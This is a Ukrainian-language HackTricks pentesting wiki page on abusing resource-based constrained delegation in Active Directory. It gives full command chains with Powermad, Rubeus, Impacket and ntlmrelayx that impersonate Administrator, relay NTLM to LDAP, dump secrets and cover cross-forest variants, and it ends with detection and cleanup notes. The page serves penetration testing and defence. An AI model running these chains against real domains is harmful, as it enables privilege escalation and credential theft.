# <span class="translation-source-anchor" id="resource-based-constrained-delegation"></span>Делегування з обмеженням на основі ресурсу

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basics-of-resource-based-constrained-delegation"></span>Основи делегування з обмеженням на основі ресурсу

Делегування з обмеженням на основі ресурсу (RBCD) подібне до [делегування з обмеженням](constrained-delegation.md), але напрямок довіри протилежний. За традиційного делегування з обмеженням визначається, до яких служб принципал може делегувати повноваження; у RBCD на **цільовому ресурсі** визначається, які принципали можуть видавати себе за користувачів для доступу до нього.<sup>[[12]](#references)</sup>

Атрибут _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ цільового об’єкта містить дескриптор безпеки, який визначає принципалів, яким дозволено діяти від імені інших ідентичностей для доступу до цього ресурсу.

Ще одна важлива відмінність полягає в тому, що принципал із достатніми **правами на запис для облікового запису комп’ютера** (`GenericAll`, `GenericWrite`, `WriteDacl`, `WriteProperty` та подібними правами) може мати змогу змінити _**msDS-AllowedToActOnBehalfOfOtherIdentity**_. Налаштування традиційного делегування з обмеженням зазвичай потребує привілейованішого адміністративного доступу.<sup>[[1]](#references)</sup>

Точніше кажучи, змінення параметрів класичного делегування з обмеженням зазвичай вимагає наявності права `SeEnableDelegationPrivilege` на контролері домену; зазвичай це право мають адміністратори з високими привілеями. У RBCD рішення визначається дескриптором безпеки цільового об’єкта, тому для цього може бути достатньо доступу на запис до відповідної властивості об’єкта комп’ютера — без зазначеного права користувача.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="new-concepts"></span>Нові поняття

Прапорець **`TrustedToAuthForDelegation`** у `userAccountControl` часто називають передумовою для **S4U2Self**, але це не зовсім так.\
Принципал служби з SPN може запитувати S4U2Self і без цього прапорця. Якщо встановлено `TrustedToAuthForDelegation`, повернений квиток служби є **переспрямовуваним**; без нього квиток зазвичай **не є переспрямовуваним**.<sup>[[5]](#references)</sup>

Традиційне делегування з обмеженням відхиляє **непереспрямовуваний TGS** на етапі S4U2Proxy. RBCD може прийняти цей квиток S4U2Self, якщо дескриптор безпеки цільового об’єкта надає дозвіл службі, яка робить запит.<sup>[[1]](#references)[[2]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="attack-structure"></span>Структура атаки

> Якщо ви маєте **привілеї, еквівалентні правам на запис** для **облікового запису комп’ютера**, можливо, ви зможете отримати привілейований доступ до цього комп’ютера.

Припустімо, що зловмисник уже має **привілеї, еквівалентні правам на запис для об’єкта комп’ютера-жертви**.

1. Зловмисник **компрометує** обліковий запис із **SPN** або **створює такий** («Служба A»). За замовчуванням автентифікований користувач домену може створити до 10 об’єктів комп’ютерів; це обмеження визначає **_MachineAccountQuota_**. Об’єкт комп’ютера автоматично отримує придатні до використання SPN.
2. Зловмисник **зловживає своїм правом WRITE** для комп’ютера-жертви (Служба B), щоб налаштувати **делегування з обмеженням на основі ресурсу, яке дозволяє Службі A видавати себе за будь-якого користувача** під час доступу до цього комп’ютера-жертви (Служба B).
3. Зловмисник використовує Rubeus для виконання **повної атаки S4U** (S4U2Self і S4U2Proxy) зі Служби A до Служби B від імені користувача, **який має привілейований доступ до Служби B**.
   1. S4U2Self (від скомпрометованого або створеного облікового запису SPN): запитати **TGS від імені Адміністратора для Служби A** (непереспрямовуваний).
   2. S4U2Proxy: використати цей **непереспрямовуваний TGS** , щоб запросити квиток служби від імені **Адміністратора** для **вузла-жертви**.
   3. Непереспрямовуваний квиток усе одно може спрацювати в цьому сценарії RBCD, оскільки Служба A має дозвіл у дескрипторі безпеки цільового ресурсу.
4. Зловмисник може виконати **pass-the-ticket** і **видати себе за** користувача, щоб отримати **доступ до цільового ServiceB**.<sup>[[1]](#references)</sup>

`MachineAccountQuota=0` закриває стандартний шлях створення комп’ютерних облікових записів, але не скасовує права на запис до цільового об’єкта комп’ютера чи контроль над наявним обліковим записом. Контрольований звичайний користувач без SPN іноді може використовуватися як суб’єкт делегування через [метод U2U без SPN](#spn-less-cross-domain--cross-forest-rbcd), зокрема в межах одного домену. Для цього шляху все одно потрібні ефективне право запису RBCD, контроль над обліковими даними користувача, який делегує, особа, яку видають за яку, що може делегуватися, сумісна поведінка шифрування Kerberos і зміна NT-хешу, що порушує роботу облікового запису. Розглядайте це як окремі передумови: порожній атрибут RBCD або нульова квота самі по собі не доводять ні успіху, ні безпеки.

Наявний дескриптор RBCD також може містити **групу** , а не безпосередньо комп’ютер, який делегує. Якщо ви контролюєте обліковий запис комп’ютера з SPN і можете додати його до цієї групи, нове членство може забезпечити шлях делегування без зміни атрибута RBCD цільового комп’ютера. Перш ніж робити висновок, що цей шлях працює, перевірте ефективний ACL групи для запису членства (включно із заборонними ACE), вкладене членство й оновлення токена, SID довіреної сторони в дескрипторі, обмеження делегування для облікового запису, за якого видають себе, і SPN цільової служби.

Щоб перевірити _**MachineAccountQuota**_ домену, можна скористатися:

```bash
Get-DomainObject -Identity "dc=domain,dc=local" -Domain domain.local | select MachineAccountQuota
```

## <span class="translation-source-anchor" id="attack"></span>Атака

### <span class="translation-source-anchor" id="creating-a-computer-object"></span>Створення об’єкта комп’ютера

Створити об’єкт комп’ютера в домені можна за допомогою **[powermad](https://github.com/Kevin-Robertson/Powermad):**<sup>[[3]](#references)[[4]](#references)</sup>

```bash
import-module powermad
New-MachineAccount -MachineAccount SERVICEA -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose

# Check if created
Get-DomainComputer SERVICEA
```

### <span class="translation-source-anchor" id="configuring-resource-based-constrained-delegation"></span>Налаштування обмеженого делегування на основі ресурсів

**За допомогою модуля Active Directory PowerShell**<sup>[[4]](#references)</sup>

```bash
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount SERVICEA$ #Assign delegation privileges
Get-ADComputer $targetComputer -Properties PrincipalsAllowedToDelegateToAccount #Check that it worked
```

**За допомогою powerview**<sup>[[3]](#references)</sup>

```bash
$ComputerSid = Get-DomainComputer FAKECOMPUTER -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$ComputerSid)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer $targetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

#Check that it worked
Get-DomainComputer $targetComputer -Properties 'msds-allowedtoactonbehalfofotheridentity'

msds-allowedtoactonbehalfofotheridentity
----------------------------------------
{1, 0, 4, 128...}
```

### <span class="translation-source-anchor" id="performing-a-complete-s4u-attack-windowsrubeus"></span>Виконання повної атаки S4U (Windows/Rubeus)

Спочатку ми створили новий об’єкт комп’ютера з паролем `123456`, тож нам потрібен хеш цього пароля:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local
```

Буде виведено хеші RC4 та AES для цього облікового запису.\
Тепер можна виконати атаку:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<aes256 hash> /aes128:<aes128 hash> /rc4:<rc4 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /domain:domain.local /ptt
```

За допомогою параметра Rubeus `/altservice` можна згенерувати більше квитків для інших служб за один запит:

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<AES 256 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /altservice:krbtgt,cifs,host,http,winrm,RPCSS,wsman,ldap /domain:domain.local /ptt
```

> [!CAUTION]
> Користувачам можна встановити прапорець **«Обліковий запис є конфіденційним і не може бути делегований».** Якщо цей прапорець увімкнено, за цей обліковий запис не можна видавати себе в межах цього процесу делегування. BloodHound показує цю властивість під час аналізу.

### <span class="translation-source-anchor" id="linux-tooling-end-to-end-rbcd-with-impacket-2024"></span>Інструменти для Linux: наскрізний RBCD за допомогою Impacket (2024+)

Якщо ви працюєте в Linux, можна виконати весь ланцюжок RBCD за допомогою офіційних інструментів Impacket:<sup>[[6]](#references)[[7]](#references)</sup>

```bash
# 1) Create attacker-controlled machine account (respects MachineAccountQuota)
impacket-addcomputer -computer-name 'FAKE01$' -computer-pass 'P@ss123' -dc-ip 192.168.56.10 'domain.local/jdoe:Summer2025!'

# 2) Grant RBCD on the target computer to FAKE01$
#    -action write appends/sets the security descriptor for msDS-AllowedToActOnBehalfOfOtherIdentity
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -dc-ip 192.168.56.10 -action write 'domain.local/jdoe:Summer2025!'

# 3) Request an impersonation ticket (S4U2Self+S4U2Proxy) for a privileged user against the victim service
impacket-getST -spn cifs/victim.domain.local -impersonate Administrator -dc-ip 192.168.56.10 'domain.local/FAKE01$:P@ss123'

# 4) Use the ticket (ccache) against the target service
export KRB5CCNAME=$(pwd)/Administrator.ccache
# Example: dump local secrets via Kerberos (no NTLM)
impacket-secretsdump -k -no-pass Administrator@victim.domain.local
```

Примітки
- Якщо ввімкнено обов’язкове підписування LDAP/LDAPS, використовуйте `impacket-rbcd -use-ldaps ...`.
- Віддавайте перевагу ключам AES; у багатьох сучасних доменах використання RC4 обмежене. Impacket і Rubeus підтримують сценарії лише з AES.
- Impacket може переписати `sname` («AnySPN») для деяких інструментів, але за можливості отримуйте правильний SPN (наприклад, CIFS/LDAP/HTTP/HOST/MSSQLSvc).

### <span class="translation-source-anchor" id="reflective-rbcd-for-an-spn-less-kerberos-only-delegator"></span>Рефлексивне RBCD для делегатора без SPN, який використовує лише Kerberos

Зловмисник, який скомпрометував обліковий запис користувача з **`msDS-AllowedToDelegateTo`, але без SPN або `TrustedToAuthForDelegation`** , не може отримати переспрямовуваний квиток-доказ, потрібний для [обмеженого делегування лише Kerberos](constrained-delegation.md#protocol-transition-vs-kerberos-only-constrained-delegation) зі звичайним S4U2Self.<sup>[[1]](#references)[[18]](#references)</sup> Якщо цей користувач може записувати атрибут RBCD у **власний** об’єкт AD, обліковий запис зі SPN під контролем зловмисника може спочатку делегувати *цьому користувачеві* .<sup>[[1]](#references)[[18]](#references)</sup> Цей перехід RBCD дає переспрямовуваний квиток для користувача, якого видано за іншу особу, до облікового запису без SPN, який стає доказом для другого запиту S4U2Proxy до SPN зі списку дозволених цілей класичного делегування скомпрометованого облікового запису.<sup>[[18]](#references)[[19]](#references)</sup>

Для першого переходу без SPN запит S4U2Proxy допоміжного облікового запису має використовувати **U2U**: `enc-tkt-in-skey` змушує KDC зашифрувати квиток ключем сеансу TGT делегатора, а не шукати ключ SPN.<sup>[[18]](#references)[[19]](#references)</sup> KDC також потрібні біт RBCD у `PA-PAC-OPTIONS`, TGT делегатора та квиток-доказ S4U2Self.<sup>[[18]](#references)[[20]](#references)</sup> Форк `getST.py` автора додає до цього запиту параметри `-nospn` і `-tgt`; підтримку `-nospn`/`-tgt` додано до основної гілки Impacket у PR #2324, тому використовуйте пов’язаний форк, а не припускайте, що стандартний `getST.py` підтримує цей крок.<sup>[[18]](#references)[[20]](#references)</sup>

У цьому прикладі передбачається, що обліковий запис `svc_web` скомпрометовано, він може змінювати власний атрибут RBCD і має дозвіл делегувати до `host/dc01.corp.local`. Також передбачається, що можна створити допоміжний обліковий запис зі SPN, RC4 дозволено, а вибраний обліковий запис `Administrator` можна використовувати для делегування. Запросіть **TGT із RC4** , використавши NT-хеш скомпрометованого облікового запису. Запустіть **перший** `getST.py` із форку автора; перегляньте вивід `describeTicket.py` і підставте нижче його **ключ сеансу TGT із RC4** . Останній `getST.py` може бути зі стандартного Impacket. Запит TGT слід виконати **до** зміни NT-хешу; ця зміна порушить роботу службового облікового запису, доки його пароль не буде скинуто.<sup>[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

```bash
pypykatz crypto nt 'OldPass!'
getTGT.py -hashes ':<CURRENT_NT_HASH>' 'corp.local/svc_web' -dc-ip 10.0.0.10
describeTicket.py svc_web.ccache
addcomputer.py -computer-name 'HELPER$' -computer-pass 'HelperPass!' -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
rbcd.py -delegate-from 'HELPER$' -delegate-to svc_web -action write -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
changepasswd.py 'corp.local/svc_web:OldPass!@10.0.0.10' -newhashes ':<RC4_TGT_SESSION_KEY>'
python3 ./getST.py -u2u -impersonate Administrator -nospn svc_web -tgt svc_web.ccache -dc-ip 10.0.0.10 'corp.local/HELPER$:HelperPass!'
KRB5CCNAME=svc_web.ccache impacket-getST -impersonate Administrator -spn host/dc01.corp.local -additional-ticket 'Administrator@svc_web@CORP.LOCAL.ccache' -k -no-pass -dc-ip 10.0.0.10 'corp.local/svc_web'
```

На відміну від [описаного нижче шляху RBCD без SPN](#spn-less-cross-domain--cross-forest-rbcd), у цьому ланцюжку обліковий запис без SPN використовується як **ціль RBCD, а потім — як делегатор класичного KCD**. Для цього все одно потрібен ще один контрольований обліковий запис зі SPN. Якщо `MachineAccountQuota=0`, замість нового комп’ютера можна використати вже контрольований обліковий запис зі SPN; нульова квота сама по собі не перешкоджає цьому шляху.<sup>[[18]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="cross-domain--cross-forest-rbcd"></span>RBCD між доменами й лісами

Якщо контрольований вами **суб’єкт, що делегує** , належить до **іншого домену** (або навіть до **іншого лісу**), ніж **комп’ютер-ресурс**, зловживання все одно є зловживанням **RBCD**, але потік квитків уже не відповідає звичній схемі в межах одного домену `S4U2Self -> S4U2Proxy`.

### <span class="translation-source-anchor" id="cross-domain-rbcd-configure-the-foreign-principal-by-sid"></span>RBCD між доменами: налаштування зовнішнього суб’єкта за SID

Якщо ви встановлюєте `msDS-AllowedToActOnBehalfOfOtherIdentity` з **іншого домену**, машину або користувача із зовнішнього домену може бути **неможливо знайти за ім’ям** у LDAP цільового домену. У такому разі налаштуйте запис делегування, указавши **SID** зовнішнього суб’єкта замість його sAMAccountName/UPN.

Це особливо актуально під час ретрансляції NTLM до LDAP за допомогою `ntlmrelayx.py`:<sup>[[9]](#references)</sup>

```bash
sudo ntlmrelayx.py -smb2support -t ldap://192.168.90.217 \
  --no-dump --no-da --no-validate-privs \
  --delegate-access \
  --escalate-user S-1-5-21-3104832133-133926542-3798009529-1106 \
  --sid
```

Notes:
- `--sid` вказує `ntlmrelayx.py` трактувати `--escalate-user` як SID, що необхідно, якщо обліковий запис із делегуванням належить до іншого домену, ніж цільовий.
- Навіть якщо утиліта виводить `User not found in LDAP`, запис делегування все одно може бути успішним, оскільки дескриптор безпеки зберігає зовнішній SID безпосередньо.

### <span class="translation-source-anchor" id="cross-domain-rbcd-cross-realm-s4u-sequence"></span>RBCD між доменами: послідовність S4U між областями Kerberos

Після додавання зовнішнього принципала до `msDS-AllowedToActOnBehalfOfOtherIdentity` робочий сценарій між доменами такий:<sup>[[9]](#references)[[13]](#references)</sup>

1. Отримайте **TGT** для принципала з делегуванням у його власному домені.
2. Запросіть **реферальний TGT** для `krbtgt/<target-domain>`.
3. На контролері домену цільового домену запросіть **реферальний S4U2Self між областями** для користувача, від імені якого здійснюється імперсонація.
4. Повернувшись до домену делегатора, запросіть власне квиток **S4U2Self** для цього користувача.
5. Виконайте **S4U2Proxy** у домені делегатора, щоб отримати реферальний квиток для цільового домену.
6. Виконайте заключний **S4U2Proxy** на контролері домену цільового домену, щоб отримати квиток служби для `cifs/host.target`, `host/host.target` тощо.

Саме тому стандартні інструменти Linux часто не працюють із RBCD між доменами:<sup>[[9]](#references)</sup>
- **realm** запиту може відрізнятися від області Kerberos TGT, використаного в `TGS-REQ`
- у ланцюжку потрібні **незалежні етапи S4U2Proxy**, а не лише `S4U2Self` або `S4U2Self`, за якими одразу виконується один `S4U2Proxy`

### <span class="translation-source-anchor" id="cross-domain-rbcd-from-linux"></span>RBCD між доменами з Linux

Synacktiv опублікувала реалізацію Impacket `getST.py`, яка відтворює послідовність між областями Kerberos у Linux, явно обробляючи обидва KDC:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py dev.asgard.local/rbcd_test\$:R[...]5 -k \
  -dc-ip 192.168.90.131 \
  -targetdc 192.168.90.217 \
  -targetdomain asgard.local \
  -impersonate thor_adm \
  -spn cifs/workstation.asgard.local

KRB5CCNAME=thor_adm@cifs_workstation.asgard.local@ASGARD.LOCAL.ccache \
  ./smbclient.py "asgard.local/thor_adm@workstation.asgard.local" \
  -k -no-pass -dc-ip 192.168.90.217
```

З практичного погляду, нові аргументи такі:
- `-dc-ip`: контролер домену з **делегуванням**
- `-targetdomain`: домен, якому належить **комп’ютер із ресурсом**
- `-targetdc`: контролер домену **ресурсного** домену

### <span class="translation-source-anchor" id="cross-forest-rbcd-limitations"></span>Обмеження RBCD між лісами

RBCD між лісами має важливе обмеження: **користувач, від імені якого здійснюється імперсонація, має належати до того самого лісу, що й принципал із делегуванням**. Іншими словами, якщо контрольований вами обліковий запис комп’ютера належить до `valhalla.local`, а цільовий ресурс — до `asgard.local`, зазвичай ви **не можете** імперсонувати довільних користувачів `asgard.local` для доступу до цього ресурсу через RBCD.<sup>[[9]](#references)</sup>

Цим усе ще можна скористатися, якщо:
- користувач із **лісу делегування** має права **локального адміністратора** (або інші привілейовані права) на хості ресурсу в іншому лісі
- довірчі відносини забезпечують потрібний шлях автентифікації, а зовнішній SID приймається в дескрипторі безпеки цільового комп’ютера

### <span class="translation-source-anchor" id="cross-forest-rbcd-protocol-quirks"></span>Особливості протоколу RBCD між лісами

RBCD між лісами — це не просто «між доменами плюс довірчі відносини». У виявленому процесі є дві особливості, які поширені інструменти історично не враховують:<sup>[[9]](#references)</sup>

1. Додатковий запит **S4U2Proxy** , у якому задано **`PA-PAC-OPTIONS=branch-aware`**
2. Квиток служби на завершальному етапі може повертатися з використанням **RC4** , навіть якщо запитувалися інші типи шифрування

Практичний процес такий:

1. Отримати TGT для суб’єкта делегування в лісі A.
2. Запросити **S4U2Self** для користувача, від імені якого здійснюється імперсонування, у лісі A.
3. Запросити **S4U2Proxy** у лісі A, щоб отримати TGT-посилання для лісу B.
4. Надіслати другий запит **S4U2Proxy** у лісі A **без** квитка S4U2Self як додаткового квитка, але з увімкненим параметром `branch-aware`, щоб отримати ще один TGT-посилання для лісу B.
5. За бажанням запросити звичайний квиток служби в лісі B для суб’єкта делегування (цей квиток не потрібен для подальшої атаки).
6. Використати квитки-посилання з кроків 3 і 4, щоб запросити в лісі B остаточний квиток **S4U2Proxy** для користувача з лісу A, від імені якого здійснюється імперсонування, до цільового SPN.

### <span class="translation-source-anchor" id="cross-forest-rbcd-from-linux"></span>RBCD між лісами з Linux

У тій самій гілці Synacktiv Impacket додано перемикач `-forest` для цієї логіки:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py -spn 'cifs/workstation.asgard.local' \
  -impersonate 'v_thor' \
  -dc-ip VALHALLA.local \
  valhalla.local/'desktop$' \
  -targetdc ASGARD.local \
  -targetdomain asgard.local \
  -aesKey 4[...]f \
  -forest
```

### <span class="translation-source-anchor" id="recursive-multi-domain-rbcd-3-domains"></span>Рекурсивний RBCD у кількох доменах (3+ домени)

У **лісах із кількома доменами** і **S4U2Self** , і **S4U2Proxy** можуть виконуватися **рекурсивно** , а не зупинятися після одного перенаправлення:

- **Рекурсивний S4U2Self**: перший `S4U2Self` надсилається до **домену користувача, від імені якого здійснюється імперсонування**, проміжні переходи між батьківськими й дочірніми доменами проходять за допомогою звичайних перенаправлень `TGS-REQ` для `krbtgt/<REALM>`, а **остаточний `S4U2Self`** надсилається у **власному домені суб’єкта делегування**.
- Це означає, що **самого лише TGT** облікового запису комп’ютера може бути достатньо, щоб видати себе за **адміністратора з іншого домену в тому самому лісі** й запросити `cifs/host`, `host/host`, `wsman/host` тощо.
- **Рекурсивний S4U2Proxy** так само проходить ланцюжком довірчих відносин: на проміжних етапах попередній квиток повторно використовується як TGT під час запиту наступного перенаправлення `krbtgt/<REALM>`, і лише на останньому етапі повертається остаточний квиток служби.<sup>[[10]](#references)</sup>

Практичний приклад у межах одного лісу:

```bash
KRB5CCNAME=MIN-FRPERSO-01\$.ccache getST.py 'minus.sub.frperso.local/MIN-FRPERSO-01$' -k -no-pass \
  -impersonate Administrator@frperso.local -self \
  -altservice cifs/min-frperso-01.minus.sub.frperso.local

KRB5CCNAME=Administrator@frperso.local@cifs_min-frperso-01.minus.sub.frperso.local@MINUS.SUB.FRPERSO.LOCAL.ccache \
  smbclient.py frperso.local/Administrator@min-frperso-01.minus.sub.frperso.local -k -no-pass
```

### <span class="translation-source-anchor" id="spn-less-cross-domain--cross-forest-rbcd"></span>RBCD між доменами / лісами без SPN

Якщо **суб’єкт делегування — користувач без SPN**, останній рекурсивний запит `S4U2Self` завершується помилкою **`KDC_ERR_S_PRINCIPAL_UNKNOWN`**. Обхідний спосіб — **повторити лише останній етап як `S4U2Self+U2U`**.<sup>[[10]](#references)</sup>

Коротко про ланцюжок зловживання:

1. Автентифікуйтеся за допомогою **NT-хешу** , щоб спрямувати KDC на **RC4-HMAC (etype 23)**.
2. Спершу запросіть **`-self -u2u`** і зберігайте цей квиток окремо від подальшого кроку проксіювання.
3. Витягніть **ключ сеансу TGT** за допомогою `describeTicket.py`.
4. Замініть **NT-хеш** користувача на цей **ключ сеансу** за допомогою `changepasswd.py -newhashes <session_key>`.
5. Повторно використайте квиток `S4U2Self+U2U` як **`-additional-ticket`** під час окремого запиту **`-proxy`** .

```bash
getST.py sub.frperso.local/Administrator -hashes ':<nthash>' \
  -impersonate Administrator@frperso.local -self -u2u
describeTicket.py Administrator.ccache
changepasswd.py sub.frperso.local/Administrator@sub-frperso-01.sub.frperso.local \
  -hashes ':<nthash>' -newhashes <tgt_session_key>
KRB5CCNAME=Administrator.ccache getST.py sub.frperso.local/Administrator -k -no-pass \
  -impersonate Administrator@frperso.local -proxy -proxydomain frpublic.local \
  -spn cifs/frpublic-01.frpublic.local -additional-ticket '<u2u_ticket.ccache>'
```

Нюанси використання:

- Якщо **перший довірений перехід уже веде до іншого лісу**, надавайте перевагу **алгоритму з урахуванням гілок** (`getST.py ... -forest`), щоб відтворити поведінку Windows. Якщо до зовнішнього лісу переходять лише **пізніше** в ланцюжку, рекурсивний процес без урахування гілок усе ще може спрацювати.<sup>[[9]](#references)</sup>
- На новіших контролерах домену **Windows Server 2022/2025** примусове використання RC4 може завершитися помилкою **`KDC_ERR_ETYPE_NOSUPP`** через застарівання RC4; унаслідок цього **RBCD без SPN може стати неможливим** , хоча класичний RBCD зі SPN і далі працює з AES.<sup>[[15]](#references)</sup>
- Виконайте **`S4U2Self+U2U` до зміни хешу/пароля користувача**: `SamrChangePasswordUser` **не** перераховує ключі Kerberos AES облікового запису, тому попередня зміна пароля може порушити подальші запити квитків.<sup>[[14]](#references)</sup>
- Обліковий запис, від імені якого виконується імперсонізація, має бути **придатним для делегування**: **Захищені користувачі** та облікові записи з **`NOT_DELEGATED`** / **«Обліковий запис конфіденційний, делегування неможливе»** блокують цей ланцюжок.

## <span class="translation-source-anchor" id="detection--hardening-notes"></span>Примітки щодо виявлення та посилення захисту

- Шляхи RBCD між доменами/лісами зазвичай і далі створюють через **зловживання ACL** або **ретрансляцію до LDAP**. Увімкніть на контролерах домену **підписування LDAP** та **прив’язування каналу LDAP** , щоб заблокувати поширені способи підготовки.
- Перевіряйте, хто може змінювати `msDS-AllowedToActOnBehalfOfOtherIdentity` в об’єктах комп’ютерів, і зіставляйте збережені SID, зокрема **сторонніх суб’єктів безпеки**.
- У середовищах із численними довірчими зв’язками перевіряйте **вибіркову автентифікацію**, **фільтрацію SID** та те, чи мають користувачі зі стороннього лісу права **локального адміністратора** на вузлах із ресурсами.

### <span class="translation-source-anchor" id="accessing"></span>Доступ

Останній командний рядок виконає **повну S4U-атаку та впровадить TGS** від імені Administrator на вузол-жертву в **пам’ять**.\
У цьому прикладі для служби **CIFS** було запитано TGS від імені Administrator, тож ви зможете отримати доступ до **C$**:

```bash
ls \\victim.domain.local\C$
```

### <span class="translation-source-anchor" id="abuse-different-service-tickets"></span>Зловживання квитками для різних служб

Дізнайтеся про [**доступні квитки служб тут**](silver-ticket.md#available-services).

## <span class="translation-source-anchor" id="enumerating-auditing-and-cleanup"></span>Перерахування, аудит і очищення

### <span class="translation-source-anchor" id="enumerate-computers-with-rbcd-configured"></span>Перерахувати комп’ютери з налаштованим RBCD

PowerShell (декодування SD для зіставлення SID):

```powershell
# List all computers with msDS-AllowedToActOnBehalfOfOtherIdentity set and resolve principals
Import-Module ActiveDirectory
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  Where-Object { $_."msDS-AllowedToActOnBehalfOfOtherIdentity" } |
  ForEach-Object {
    $raw = $_."msDS-AllowedToActOnBehalfOfOtherIdentity"
    $sd  = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $raw, 0
    $sd.DiscretionaryAcl | ForEach-Object {
      $sid  = $_.SecurityIdentifier
      try { $name = $sid.Translate([System.Security.Principal.NTAccount]) } catch { $name = $sid.Value }
      [PSCustomObject]@{ Computer=$_.ObjectDN; Principal=$name; SID=$sid.Value; Rights=$_.AccessMask }
    }
  }
```

Impacket (читання або очищення однією командою):

```bash
# Read who can delegate to VICTIM
impacket-rbcd -delegate-to 'VICTIM$' -action read 'domain.local/jdoe:Summer2025!'
```

### <span class="translation-source-anchor" id="cleanup--reset-rbcd"></span>Очищення / скидання RBCD

- PowerShell (очистити атрибут):

```powershell
Set-ADComputer $targetComputer -Clear 'msDS-AllowedToActOnBehalfOfOtherIdentity'
# Or using the friendly property
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount $null
```

- Impacket:

```bash
# Remove a specific principal from the SD
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -action remove 'domain.local/jdoe:Summer2025!'
# Or flush the whole list
impacket-rbcd -delegate-to 'VICTIM$' -action flush 'domain.local/jdoe:Summer2025!'
```

## <span class="translation-source-anchor" id="kerberos-errors"></span>Помилки Kerberos

- **`KDC_ERR_ETYPE_NOTSUPP`**: це означає, що Kerberos налаштовано не використовувати DES або RC4, а ви надаєте лише хеш RC4. Надайте Rubeus принаймні хеш AES256 (або просто передайте йому хеші RC4, AES128 і AES256). Приклад: `[Rubeus.Program]::MainString("s4u /user:FAKECOMPUTER /aes256:CC648CF0F809EE1AA25C52E963AC0487E87AC32B1F71ACC5304C73BF566268DA /aes128:5FC3D06ED6E8EA2C9BB9CC301EA37AD4 /rc4:EF266C6B963C0BB683941032008AD47F /impersonateuser:Administrator /msdsspn:CIFS/M3DC.M3C.LOCAL /ptt".split())`
- **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** під час `-self` для звичайного користувача: імовірно, делегувальний принципал **не має SPN**. Повторіть **останній перехід** як **`S4U2Self+U2U`** замість звичайного `S4U2Self`.<sup>[[10]](#references)</sup>
- **`KDC_ERR_ETYPE_NOSUPP`** під час **RBCD без SPN**: новіші контролери домену можуть відхиляти примусовий шлях **RC4-HMAC** , необхідний для трюку `S4U2Self+U2U` із підміною ключа сеансу. Спробуйте натомість класичний шлях RBCD із **SPN** , використовуючи AES.<sup>[[10]](#references)[[15]](#references)</sup>
- **`KRB_AP_ERR_SKEW`**: це означає, що час на поточному комп’ютері відрізняється від часу на контролері домену, через що Kerberos працює некоректно.
- **`preauth_failed`**: це означає, що вказані ім’я користувача та хеші не працюють для входу. Можливо, ви забули додати «$» до імені користувача під час генерування хешів (`.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local`)
- **`KDC_ERR_BADOPTION`** під час S4U2Proxy: перевірте обмеження делегування облікового запису, що імітується, прапорець forwardable у квитку-доказі, а також чи дозволяють класичний KCD або дескриптор RBCD цільового об’єкта цей перехід. Це **помилка політики делегування KDC**, а не перевірка того, чи працює цільова служба або чи має користувач доступ на рівні програми. Якщо цільовий SPN не зареєстровано, зазвичай натомість виникає помилка **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** .<sup>[[21]](#references)[[22]](#references)</sup>

## <span class="translation-source-anchor" id="notes-relays-and-alternatives"></span>Примітки, ретрансляції та альтернативи

- Якщо LDAP фільтрується, можна також записати SD RBCD через AD Web Services (ADWS). Дивіться:


{{#ref}}
adws-enumeration.md
{{#endref}}

- Ланцюжки ретрансляції Kerberos часто завершуються налаштуванням RBCD, щоб одним кроком отримати локальні права SYSTEM. Практичні приклади від початку до кінця:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

- Якщо підписування LDAP і прив’язування до каналу **вимкнено** і ви можете створити обліковий запис комп’ютера, такі інструменти, як **KrbRelayUp** , можуть ретранслювати спровоковану автентифікацію Kerberos до LDAP і встановити `msDS-AllowedToActOnBehalfOfOtherIdentity` для вашого облікового запису комп’ютера в об’єкті цільового комп’ютера, а потім негайно видати себе за **Administrator** через S4U з іншого хоста.<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Як розхитати ситуацію: зловживання делегуванням з обмеженнями на основі ресурсів для атаки на Active Directory](https://eladshamir.com/2019/01/28/Wagging-the-Dog.html)
- [2] [Ще одне слово про делегування — harmj0y](https://blog.harmj0y.net/redteaming/another-word-on-delegation/)
- [3] [Делегування Kerberos з обмеженнями на основі ресурсів: перехоплення об’єкта комп’ютера](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/resource-based-constrained-delegation-ad-computer-object-take-over-and-privilged-code-execution#modifying-target-computers-ad-object)
